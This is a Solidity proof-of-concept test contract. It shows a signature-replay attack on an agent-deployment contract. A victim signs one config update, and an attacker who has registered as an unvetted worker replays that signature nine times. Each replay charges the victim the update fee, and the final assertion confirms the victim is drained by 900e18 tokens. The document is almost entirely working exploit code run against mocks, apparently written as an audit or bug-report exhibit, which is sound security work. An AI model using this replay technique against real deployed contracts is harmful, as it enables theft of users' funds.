// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9120_L01_r4 is ExhibitHarness {
    address internal victim;
    address internal attacker = address(0xBAD);
    address internal relayer = address(0xCAFE);

    uint256 internal constant VICTIM_PK = 0xB0B;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "server";
    string internal constant CONFIG = "config";
    string internal constant SIG_SERVER = "app.crestal.network";

    bytes32 internal projectId;
    bytes32 internal requestID;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(attacker);
        _attacker(relayer);

        _setup();
        _attack();
    }

    function _setup() internal {
        // normal owner configuration: standard payment token + update fee
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // victim: normal user, approves protocol for fees and creates an agent
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        projectId = keccak256("project1");
        requestID = blueprint.createAgentWithToken(projectId, PROPOSAL, address(0), SERVER_URL, address(mockToken));
        vm.stopPrank();

        // attacker registers as a worker (no vetting) and picks up the open request
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"1234");
        blueprint.submitDeploymentRequest(projectId, requestID);
        vm.stopPrank();

        // victim signs ONE config update (to be submitted via relayer); attacker captures it
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SIG_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    bytes internal sig;

    function _attack() internal {
        // attacker replays the same signature many times; each call charges the
        // victim the UPDATE_AGENT_OP fee (no nonce / used-signature tracking)
        for (uint256 i = 0; i < 9; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, CONFIG, sig
            );
        }

        // victim authorized a single 100e18 update, but lost 900e18
        assertEq(mockToken.balanceOf(victim), 100e18, "victim drained via signature replay");
    }
}
